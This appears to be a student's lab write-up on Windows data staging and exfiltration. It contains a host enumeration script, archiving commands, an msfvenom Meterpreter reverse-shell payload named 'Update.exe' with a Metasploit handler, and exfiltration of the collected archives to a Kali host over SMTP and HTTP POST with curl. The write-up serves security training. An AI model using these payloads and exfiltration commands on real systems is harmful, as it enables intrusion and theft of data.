## prerequisites 
1. install 7zip from the website 
2. check to make sure the other compression tools are installed doing as follows:
tar --version
makecab /?
diantz /?
Get-Command Compress-Archive

## task 1

I used the following script written in a .ps1 file to complete the first section:
New-Item -ItemType Directory -Path C:\temp -Force

whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1 

2. five other usable LOLBins
(format later from docs)

3. create a dir for your archived files 
`New-Item -ItemType Directory -Path C:\archives -Force`

then archive them to the new folder

Compress-Archive -Path C:\temp\*.txt ` 

-DestinationPath C:\archives\enumeration-powershell.zip ` 

-Force

<img width="391" height="49" alt="image" src="https://github.com/user-attachments/assets/207f849d-c9c0-4d36-96cb-a1b75a316032" />


use ` Get-Item C:\archives\enumeration-powershell.zip ` to show the zipped files it should look something like the following 
<img width="372" height="110" alt="image" src="https://github.com/user-attachments/assets/85c3d643-a81d-4efe-8c13-9bfd6c2bdec3" />


to use tar run 
` tar -czf C:\archives\enumeration-tar.tar.gz -C C:\temp . `

to verify run

` Get-Item C:\archives\enumeration-tar.tar.gz `

<img width="436" height="124" alt="image" src="https://github.com/user-attachments/assets/6fdbca78-7234-4872-b3b7-7bf8aa844ee8" />


for 7zip run

`& "C:\Tools\7zip\7zr.exe" a C:\archives\enumeration-7zip.7z C:\temp\*.txt`

<img width="407" height="155" alt="image" src="https://github.com/user-attachments/assets/8e9abcc1-21dd-48c5-8545-450c92daaa73" />

# Data Staging and Exfiltration

## Prerequisites

1. Install **7-Zip**.
2. Verify the other compression tools are available:

```powershell
tar --version
makecab /?
diantz /?
Get-Command Compress-Archive
```

---

# Task 1: Enumeration and Compression

## System Enumeration

I created `C:\temp` and used a PowerShell script to collect system information into individual text files.

```powershell
New-Item -ItemType Directory -Path C:\temp -Force

whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1
tasklist > C:\temp\02_running_processes.txt 2>&1
netstat -ano > C:\temp\03_network_connections.txt 2>&1
sc.exe query > C:\temp\04_running_services.txt 2>&1
net.exe user > C:\temp\05_local_users.txt 2>&1
net.exe localgroup > C:\temp\06_local_groups.txt 2>&1
net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1
ipconfig /all > C:\temp\08_network_configuration.txt 2>&1
netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1
arp -a > C:\temp\10_arp_table.txt 2>&1
net.exe session > C:\temp\11_smb_sessions.txt 2>&1
systeminfo > C:\temp\12_system_information.txt 2>&1
```

**Screenshot:**  
[INSERT ENUMERATION SCRIPT/OUTPUT SCREENSHOT HERE]

---

## Additional LOLBins

Five additional usable LOLBins were also identified and tested.

**Screenshot:**  
[INSERT LOLBIN SCREENSHOT HERE]

---

## Archive Directory

I created a directory to store the compressed enumeration files.

```powershell
New-Item -ItemType Directory -Path C:\archives -Force
```

---

## PowerShell ZIP

The enumeration files were compressed using PowerShell's `Compress-Archive`.

```powershell
Compress-Archive -Path C:\temp\*.txt `
-DestinationPath C:\archives\enumeration-powershell.zip `
-Force
```

The archive was verified with:

```powershell
Get-Item C:\archives\enumeration-powershell.zip
```

**Screenshot:**  
[INSERT POWERSHELL ZIP SCREENSHOT HERE]

**Verification Screenshot:**  
[INSERT POWERSHELL ZIP VERIFICATION SCREENSHOT HERE]

---

## TAR.GZ

The enumeration files were compressed into a `.tar.gz` archive.

```powershell
tar -czf C:\archives\enumeration-tar.tar.gz -C C:\temp .
```

The archive was verified with:

```powershell
Get-Item C:\archives\enumeration-tar.tar.gz
```

**Screenshot:**  
[INSERT TAR.GZ VERIFICATION SCREENSHOT HERE]

---

## 7-Zip

The files were compressed using 7-Zip.

```powershell
& "C:\Tools\7zip\7zr.exe" a C:\archives\enumeration-7zip.7z C:\temp\*.txt
```

**Screenshot:**  
[INSERT 7-ZIP SCREENSHOT HERE]

---

## MakeCab

I created a PowerShell script that generated a `.ddf` file for `makecab`.

```powershell
$ddf = @(
'.OPTION EXPLICIT'
'.Set CabinetNameTemplate=enumeration-makecab.cab'
'.Set DiskDirectoryTemplate=C:\archives'
'.Set CompressionType=MSZIP'
'.Set Cabinet=on'
'.Set Compress=on'
)

$ddf += Get-ChildItem C:\temp\*.txt | ForEach-Object { $_.FullName }

$ddf | Set-Content C:\archives\makecab.ddf

makecab /F C:\archives\makecab.ddf
```

The archive was verified using:

```powershell
Get-Item C:\archives\enumeration-makecab.cab
```

**Screenshot:**  
<img width="368" height="161" alt="image" src="https://github.com/user-attachments/assets/8aa8409c-a2fb-4324-b21c-33fd5bf85072" />

---

## Final Archive Verification

After creating the archives, I displayed everything inside `C:\archives`.

```powershell
Get-ChildItem C:\archives
```

**Screenshot:**  
<img width="404" height="138" alt="image" src="https://github.com/user-attachments/assets/9dc7daf3-a554-4b03-b72c-4af3e86627d7" />

---

# Task 2: File Transfer and Meterpreter

## Payload Creation

On the Kali VM, I created the Windows payload.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f exe > Update.exe
```

---

## Metasploit Handler

I launched Metasploit.

```bash
msfconsole
```

Then configured the multi-handler.

```text
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <KALI_IP>
set LPORT 4444
run
```

---

## Python Web Server

I started a Python web server on Kali so the file could be accessed from the Windows VM.

```bash
python3 -m http.server 80
```

**Screenshot:**  
img width="576" height="442" alt="image" src="https://github.com/user-attachments/assets/e107ccd4-88f3-4de2-8366-da7669955a5c" />

---

## Meterpreter Connection

After completing the required lab security configuration, the payload was executed and a Meterpreter session connected back to Kali.

**Screenshot:**  
<img width="419" height="70" alt="image" src="https://github.com/user-attachments/assets/c98c1d12-5ee8-4ceb-a371-e96656e1b79b" />

---

## Download Enumeration Files

From the Meterpreter session, I downloaded the enumeration directory.

```text
download c:\temp
```

**Screenshots:**  
<img width="656" height="608" alt="image" src="https://github.com/user-attachments/assets/3371a5a3-115a-4531-bfb3-b4a93a539121" />

<img width="949" height="219" alt="image" src="https://github.com/user-attachments/assets/0b271a1d-41b7-4624-8475-f6abae661169" />

---


# Task 3: Archive Decompression and Verification

## 7-Zip Archive

Created an extraction directory and decompressed the `.7z` archive.

```bash
mkdir extract-7zip
7z x enumeration-7zip.7z -oextract-7zip
ls -lah extract-7zip
```

---

## ZIP Archive

Created an extraction directory and decompressed the `.zip` archive.

```bash
mkdir extract-zip
unzip enumeration-powershell.zip -d extract-zip
ls -lah extract-zip
```

---

## TAR.GZ Archive

Created an extraction directory and decompressed the `.tar.gz` archive.

```bash
mkdir extract-tar
tar -xvzf enumeration-tar.tar.gz -C extract-tar
ls -lah extract-tar
```

---

## File Verification

The extracted files were listed and one file from each archive was opened to verify that it was readable and matched the original data.

```bash
find extract-7zip -type f
find extract-zip -type f
find extract-tar -type f
```

Videos:


https://github.com/user-attachments/assets/3b056268-0603-4f2b-9913-795919d9b9a0



https://github.com/user-attachments/assets/12707577-4ce7-40b1-8f95-13021068cd9c


## Questions

**Which archive format produced the smallest file?**  
The 7-Zip archive was the smallest at approximately **7.1 KB**.

**Which compression tool was easiest to use?**  
ZIP was the easiest because the `zip` and `unzip` commands were simple and straightforward it also required no setup on the Windows box to use.



## Task 4: Non-Standard Protocol Exfiltration (20 pts)

This task demonstrates two methods of transferring collected data over protocols that may not immediately stand out as traditional file-transfer mechanisms: **SMTP** and **HTTP POST requests**.

---

### SMTP Exfiltration

SMTP can be abused to transfer previously collected data by attaching files to email messages and sending them to an attacker-controlled mail server.

#### 1. Configure the SMTP Listener on Kali

Install the Python SMTP server package:

```bash
sudo apt install python3-aiosmtpd -y
```

Start the SMTP listener and save all received SMTP traffic to a file:

```bash
sudo python3 -m aiosmtpd -n -l 0.0.0.0:25 > /tmp/smtp_capture.txt
```

> Leave this terminal running while the files are transmitted. After sending the email, wait approximately 45 seconds before stopping the listener to reduce the chance of incomplete or corrupted output.

**Screenshot Placeholder:** SMTP listener running on Kali

---

#### 2. Send the Archives from Windows

Use PowerShell to send the collected archives as email attachments:

```powershell
Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\enum_stage1.7z","C:\temp\enum_stage2.tar.gz","C:\temp\enum_stage3.zip","C:\temp\enum_stage4.cab" -SmtpServer 10.0.17.37 -Port 25
```

**Screenshot Placeholder:** PowerShell command sending the attached archives

---

#### 3. Create the Attachment Extraction Script

Create a Python script on Kali that reads the captured SMTP message and extracts the attached files:

```bash
cat > /tmp/extract_smtp.py << 'EOF'
from email import message_from_string
import os
import re

SAVE_DIR = "/home/kali/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

# Read the captured SMTP output
with open('/tmp/smtp_capture.txt', 'r') as f:
    content = f.read()

# Extract the email content between DATA markers
match = re.search(r'b\'(.*?)\'', content, re.DOTALL)
if not match:
    # Try finding raw email content directly
    start = content.find('Content-Type:')
    email_content = content[start:]
else:
    email_content = match.group(1)

msg = message_from_string(email_content)
saved = 0
for part in msg.walk():
    if part.get_content_disposition() == 'attachment':
        filename = part.get_filename()
        data = part.get_payload(decode=True)
        filepath = os.path.join(SAVE_DIR, filename)
        with open(filepath, 'wb') as f:
            f.write(data)
        print(f"Saved: {filename} ({len(data)} bytes)")
        saved += 1

print(f"Done. Extracted {saved} attachments.")
EOF
```

**Screenshot Placeholder:** SMTP extraction script created on Kali

---

#### 4. Extract the Received Attachments

Run the script with elevated permissions:

```bash
sudo python3 /tmp/extract_smtp.py
```

The extracted archives should appear in:

```text
/home/kali/Desktop/smtp_exfil/
```

![SMTP Exfiltration Result](https://private-user-images.githubusercontent.com/179942443/656229288-41c14dfc-b5a1-4aa4-91c9-475c51392158.png?jwt=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3OTAxMzI0MDAsIm5iZiI6MTc5MDEzMjEwMCwicGF0aCI6Ii8xNzk5NDI0NDMvNjU2MjI5Mjg4LTQxYzE0ZGZjLWI1YTEtNGFhNC05MWM5LTQ3NWM1MTM5MjE1OC5wbmc_WC1BbXotQWxnb3JpdGhtPUFXUzQtSE1BQy1TSEEyNTYmWC1BbXotQ3JlZGVudGlhbD1BS0lBVkNPRFlMU0E1M1BRSzRaQSUyRjIwMjYwOTIzJTJGdXMtZWFzdC0xJTJGczMlMkZhd3M0X3JlcXVlc3QmWC1BbXotRGF0ZT0yMDI2MDkyM1QwMjU1MDBaJlgtQW16LUV4cGlyZXM9MzAwJlgtQW16LVNpZ25hdHVyZT03ZWM0ZTliMzc0NmU1YjE5NmU4MjE0MWFlNjI0MTkxZGMxNTZjOTIwNDU5NmY0NWM4NjdjNTQyYjI0ZWFiYzQ0JlgtQW16LVNpZ25lZEhlYWRlcnM9aG9zdCZyZXNwb25zZS1jb250ZW50LXR5cGU9aW1hZ2UlMkZwbmcifQ.Mq5i6zRIOQGrELnmJMsIC4Uc-chouhs5VatBvUusKpw)

[SMTP Video Demo](https://drive.google.com/file/d/17ne6PH2yUbpcjaHgMlpUlYRDqXTnAaq4/view?usp=sharing)

---

### HTTP Exfiltration

HTTP POST requests can also be used to transfer files from a client to a remote server. In this lab, the archives were uploaded from Windows to a Kali-hosted HTTP upload server.

#### 1. Start an HTTP Upload Server on Kali

Install `pipx` and the Python `uploadserver` package:

```bash
sudo apt update && sudo apt install pipx -y
pipx install uploadserver
```

Move to the Desktop and start the server on port `8080`:

```bash
cd ~/Desktop
uploadserver 8080
```

**Screenshot Placeholder:** HTTP upload server running on Kali

---

#### 2. Upload the Archives from Windows

Use `curl.exe` to send each archive to the Kali server using HTTP POST requests:

```powershell
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage1.7z"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage2.tar.gz"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage3.zip"
curl.exe -X POST http://10.0.17.37:8080/upload -F "files=@C:\temp\enum_stage4.cab"
```

**Screenshot Placeholder:** Windows HTTP POST upload commands

---

#### 3. Verify the Uploaded Files

After the transfers completed, the files were verified on the Kali system to confirm that all four archives were successfully received.

![HTTP Upload Verification](https://private-user-images.githubusercontent.com/179942443/656218465-e6e374f9-0c59-4fe5-bdf9-29dd5e346546.png?jwt=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJnaXRodWIuY29tIiwiYXVkIjoicmF3LmdpdGh1YnVzZXJjb250ZW50LmNvbSIsImtleSI6ImtleTUiLCJleHAiOjE3OTAxMzI0MDAsIm5iZiI6MTc5MDEzMjEwMCwicGF0aCI6Ii8xNzk5NDI0NDMvNjU2MjE4NDY1LWU2ZTM3NGY5LTBjNTktNGZlNS1iZGY5LTI5ZGQ1ZTM0NjU0Ni5wbmc_WC1BbXotQWxnb3JpdGhtPUFXUzQtSE1BQy1TSEEyNTYmWC1BbXotQ3JlZGVudGlhbD1BS0lBVkNPRFlMU0E1M1BRSzRaQSUyRjIwMjYwOTIzJTJGdXMtZWFzdC0xJTJGczMlMkZhd3M0X3JlcXVlc3QmWC1BbXotRGF0ZT0yMDI2MDkyM1QwMjU1MDBaJlgtQW16LUV4cGlyZXM9MzAwJlgtQW16LVNpZ25hdHVyZT1jMGE5OGRlMjY1NmUxMTYyNGY5NDIwNjIyMjA0ODAyN2VkOGQwNjhkMDFmZjJhZTMzMDA4MDI0OWM4NGMzNzhiJlgtQW16LVNpZ25lZEhlYWRlcnM9aG9zdCZyZXNwb25zZS1jb250ZW50LXR5cGU9aW1hZ2UlMkZwbmcifQ.b60yqlSweDBZk5RggSPi53qfghcK_5WX9o3h8HhuEEs)

[HTTP Video Demo](https://drive.google.com/file/d/18fs3wFB6l-OYU7fgOvt8_O5G5aHB3fFx/view?usp=sharing)

---

## Reflection

### 1. What did you like most about this exercise?

I enjoyed the self-guided exploration aspect of this lab the most. Being able to research different LOLBins and experiment with less common exfiltration techniques made the assignment more interesting and gave me more freedom to explore different tools and methods.

### 2. What did you like least about this exercise?

Task 1 was probably my least favorite part. Although researching the different LOLBins was useful, finding and documenting each one became somewhat repetitive. The later tasks felt much more hands-on, which I found more engaging.
